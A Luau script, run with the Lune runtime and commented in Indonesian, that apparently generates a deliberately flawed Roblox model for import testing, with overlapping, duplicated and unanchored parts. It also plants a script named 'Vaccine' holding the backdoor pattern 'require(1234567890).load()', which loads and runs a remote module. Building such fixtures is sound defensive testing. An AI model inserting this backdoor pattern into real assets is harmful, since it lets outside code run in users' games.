-- Membuat model kotor untuk tes impor: z-fight, celah, duplikat, tidak di-anchor, pintu belakang.
local fs = require("@lune/fs")
local process = require("@lune/process")
local roblox = require("@lune/roblox")

local model = roblox.Instance.new("Model")
model.Name = "Kotor"
local function part(name: string, x: number, y: number, z: number, sx: number, sy: number, sz: number)
	local p = roblox.Instance.new("Part")
	p.Name = name
	p.Size = roblox.Vector3.new(sx, sy, sz)
	p.CFrame = roblox.CFrame.new(x, y, z)
	p.Parent = model
end
part("Lantai", 0, 0, 0, 20, 1, 20)
part("Karpet", 0, 0, 0, 4, 1, 4)
part("Tembok", 0, 5.5, 5, 4, 10, 1)
part("Tembok2", 4.03, 5.5, 5, 4, 10, 1)
part("Tembok2", 4.03, 5.5, 5, 4, 10, 1)
local s = roblox.Instance.new("Script")
s.Name = "Vaccine"
s.Source = "require(1234567890).load()"
s.Parent = model
fs.writeFile(process.args[1], roblox.serializeModel({ model }))
